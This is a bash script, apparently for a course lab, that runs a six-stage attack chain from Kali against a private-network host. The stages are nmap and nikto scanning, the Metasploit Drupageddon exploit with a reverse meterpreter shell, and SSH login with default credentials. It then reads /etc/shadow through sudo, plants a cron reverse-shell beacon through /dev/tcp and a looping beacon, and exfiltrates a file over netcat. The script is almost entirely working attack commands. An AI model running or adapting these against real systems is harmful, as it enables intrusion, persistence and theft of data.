#!/bin/bash
# Kali: the six-stage custom attack. The capture itself runs on the sensor.
set -u
T=192.168.175.135
A=192.168.175.131
mkdir -p /home/kali/cne417/pcaps
sudo chown -R kali:kali /home/kali/cne417
command -v nikto >/dev/null || echo "NO_NIKTO"

echo "=== 4.1 reconnaissance: nmap -sS -sV -p- ==="
sudo nmap -sS -sV -p- -T4 -Pn $T 2>&1 | tee /tmp/p4-nmap.txt
echo "=== 4.1b web probes ==="
curl -s -m 10 -o /dev/null -w "http_root=%{http_code}\n" http://$T/
curl -s -m 10 http://$T/ | head -8
curl -s -m 10 -o /dev/null -w "phpMyAdmin=%{http_code}\n" http://$T/phpMyAdmin/
curl -s -m 10 -o /dev/null -w "dav=%{http_code}\n" http://$T/dav/

echo "=== 4.2 vulnerability scan: nikto ==="
timeout 420 nikto -h http://$T/ 2>&1 | tee /tmp/p4-nikto.txt

echo "=== 4.2b metasploit auxiliary scanners and the rest of the chain ==="
cat > /tmp/p4.rc <<'RCEOF'
spool /tmp/p4-msf.log
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
setg ExitOnSession false

echo === 4.2 auxiliary scanners ===
use auxiliary/scanner/smb/smb_version
run
use auxiliary/scanner/ftp/ftp_version
run
use auxiliary/scanner/ssh/ssh_version
run
sleep 3

echo === 4.3 initial foothold drupal_drupageddon 80 ===
use exploit/multi/http/drupal_drupageddon
set PAYLOAD php/meterpreter/reverse_tcp
set RPORT 80
set TARGETURI /drupal/
run
sleep 30
sessions -l

echo === 4.4 enumeration: own console, see 4.4 block below ===

echo === 4.4 privilege escalation: reuse the account the enumeration exposed ===
use auxiliary/scanner/ssh/ssh_login
set USERNAME vagrant
set PASSWORD vagrant
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 10
sessions -l
sessions -i 2 -c "id"
sessions -i 2 -c "echo vagrant | sudo -S -l 2>&1 | tail -6"
sessions -i 2 -c "echo vagrant | sudo -S -i id 2>&1 | tail -2"
sessions -i 2 -c "echo vagrant | sudo -S head -3 /etc/shadow 2>&1"
echo === 4.4 users, services and home from the SSH foothold ===
sessions -i 2 -c "id; echo ---users; cut -d: -f1 /etc/passwd | head -18; echo ---services; netstat -ant | head -14; echo ---home; ls -la /home"

echo === 4.5 C2: upgrade the root session to meterpreter ===
sessions -u 2
sleep 50
sessions -l
sessions -i 3 -c "getuid; sysinfo" 2>/dev/null || sessions -i 4 -c "getuid; sysinfo"

echo === 4.5 the C2 listener, started in its own console ===
echo === 4.5 cron state and firewall on the target ===
sessions -i 2 -c "date -u; /etc/init.d/cron start; sleep 2; ps aux | grep [c]ron | head -2; echo ---iptables; iptables -L -n 2>/dev/null | head -8; echo ---spool; ls -ld /var/spool/cron/crontabs; echo ---testjob; echo '* * * * * /bin/echo CRON_RAN >> /tmp/cron-test.txt' | crontab -; crontab -l; ls -l /var/spool/cron/crontabs/"
echo === 4.5 does cron actually run a job here ===
sleep 100
sessions -i 2 -c "date -u; cat /tmp/cron-test.txt 2>/dev/null || echo NO_CRON_RUN; tail -8 /var/log/syslog 2>/dev/null | grep -i cron"
echo === 4.5 can the target reach the C2 port ===
sessions -i 2 -c "timeout 8 bash -c 'echo hello > /dev/tcp/192.168.175.131/4445'; echo devtcp_rc=$?; (bash -c 'bash -i >& /dev/tcp/192.168.175.131/4445 0>&1' >/dev/null 2>&1 &); sleep 2; echo nc_test_started"
echo === 4.5 install the beacon ===
sessions -i 2 -c "(crontab -l 2>/dev/null | grep -v 4445; echo '* * * * * /bin/bash -c \"bash -i >& /dev/tcp/192.168.175.131/4445 0>&1\"') | crontab -; echo ---installed; crontab -l"
echo === 4.5 wait for the beacon to call back by itself ===
sleep 180
sessions -l
echo === 4.5 the reconnecting beacon on the foothold ===
sessions -i 2 -c "(nohup bash -c 'while true; do bash -i >& /dev/tcp/192.168.175.131/4445 0>&1; sleep 20; done' >/dev/null 2>&1 &) ; sleep 2; pgrep -fl '4445' | head -3"
sleep 30
sessions -l

echo === 4.6 exfiltration: dummy file on the target ===
sessions -i 2 -c "echo CNE417_EXFIL_$(date -u +%Y%m%dT%H%M%SZ) > /tmp/cne417-exfil.txt; cat /tmp/cne417-exfil.txt; sha256sum /tmp/cne417-exfil.txt; ls -l /tmp/cne417-exfil.txt"
echo === 4.6 the same file over netcat to 9001 ===
sessions -i 2 -c "nc 192.168.175.131 9001 < /tmp/cne417-exfil.txt; echo exfil_rc=$?"
sleep 12

echo === cleanup of the cron entry ===
sessions -i 2 -c "crontab -r; echo cron_removed"
echo === sessions at the end ===
sessions -l
echo === END PART 4 ===
spool off
exit
RCEOF
echo "=== kali firewall state before the run"
sudo iptables -L -n 2>/dev/null | head -8
echo "=== 4.4 enumeration in its own console, its own time limit ==="
cat > /tmp/p4enum.rc <<'RCEOF'
setg RHOSTS 192.168.175.135
setg THREADS 4
echo === 4.4 users seen over SMB ===
use auxiliary/scanner/smb/smb_enumusers
run
echo === 4.4 shares seen over SMB ===
use auxiliary/scanner/smb/smb_enumshares
run
echo === 4.4 services seen over TCP ===
use auxiliary/scanner/portscan/tcp
set PORTS 21,22,23,25,80,139,445,3306,3632,5432,6667,9001
set TIMEOUT 10
run
exit
RCEOF
timeout 300 msfconsole -q -r /tmp/p4enum.rc 2>&1 | tail -120
echo "enum_rc=$?"
echo "=== 4.4 enumeration over the SSH foothold ==="
sshpass -p vagrant ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 vagrant@192.168.175.135 'id; echo ---users; cut -d: -f1,3 /etc/passwd | head -18; echo ---services; netstat -ant | head -16; echo ---home; ls -la /home' 2>&1

pkill -f 'nc -lvnp 9001' 2>/dev/null; sleep 1
rm -f /tmp/p4-9001-received.txt
nohup nc -lvnp 9001 > /tmp/p4-9001-received.txt 2>/tmp/p4-9001.err < /dev/null &
sleep 2
ss -ltn 2>/dev/null | grep -q ':9001 ' && echo BOUND_9001 || echo NOT_BOUND_9001
echo "=== 4.5 the C2 listener in its own console ==="
cat > /tmp/p4handler.rc <<'RCEOF'
spool /tmp/p4-handler.log
use exploit/multi/handler
set PAYLOAD cmd/unix/reverse_bash
set LHOST 192.168.175.131
set LPORT 4445
set ExitOnSession false
set SessionCommunicationTimeout 0
exploit -j
sleep 1200
exit
RCEOF
nohup msfconsole -q -r /tmp/p4handler.rc > /tmp/p4-handler.out 2>&1 &
sleep 30
ss -ltn 2>/dev/null | grep -q ':4445 ' && echo LISTENER_BOUND_4445 || echo LISTENER_NOT_BOUND_4445
echo kali | sudo -S timeout 1500 msfconsole -q -r /tmp/p4.rc
echo "=== 4.5 what the C2 console recorded ==="
tail -40 /tmp/p4-handler.log 2>/dev/null
ss -tn 2>/dev/null | grep ':4445' | head -6
pkill -f p4handler.rc 2>/dev/null; echo handler_stopped
echo "msf_rc=$?"
echo "=== what arrived on 9001"
cat /tmp/p4-9001-received.txt 2>/dev/null
sha256sum /tmp/p4-9001-received.txt 2>/dev/null
